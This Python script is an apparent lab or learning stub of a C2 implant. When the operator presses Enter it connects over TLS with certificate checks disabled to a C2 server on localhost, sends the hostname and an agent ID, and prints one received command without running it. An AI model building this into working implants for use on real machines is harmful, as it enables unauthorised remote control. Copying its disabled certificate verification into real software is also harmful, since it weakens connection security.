#!/usr/bin/env python3
"""
Manual Control - Only runs when you tell it to
"""

import socket
import ssl
import json
import platform
import os

class ManualImplant:
    def __init__(self):
        self.c2_host = 'localhost'
        self.c2_port = 8443
        self.agent_id = f"MANUAL-{platform.node()}"
    
    def connect_once(self):
        """Connect only when manually triggered"""
        try:
            print("🔄 Manual connection initiated...")
            
            context = ssl.create_default_context()
            context.check_hostname = False
            context.verify_mode = ssl.CERT_NONE
            
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            ssl_sock = context.wrap_socket(sock, server_hostname=self.c2_host)
            ssl_sock.settimeout(10)
            
            ssl_sock.connect((self.c2_host, self.c2_port))
            
            # Send info
            system_info = {
                'agent_id': self.agent_id,
                'hostname': platform.node(),
                'manual_connection': True
            }
            
            ssl_sock.send(json.dumps(system_info).encode())
            print("✅ Connected to C2!")
            
            # Wait for command
            try:
                data = ssl_sock.recv(1024)
                if data:
                    command = json.loads(data.decode())
                    print(f"📨 Received: {command}")
            except socket.timeout:
                print("⏰ No command received (timeout)")
            
            ssl_sock.close()
            print("🔒 Connection closed")
            
        except Exception as e:
            print(f"❌ Connection failed: {e}")

def main():
    implant = ManualImplant()
    
    print("🎮 MANUAL CONTROL IMPLANT")
    print("=" * 40)
    print("This implant only connects when you press Enter")
    print("Press Ctrl+C to exit")
    print("=" * 40)
    
    try:
        while True:
            input("\nPress Enter to connect to C2...")
            implant.connect_once()
    except KeyboardInterrupt:
        print("\n👋 Exiting manual control")

if __name__ == "__main__":
    main()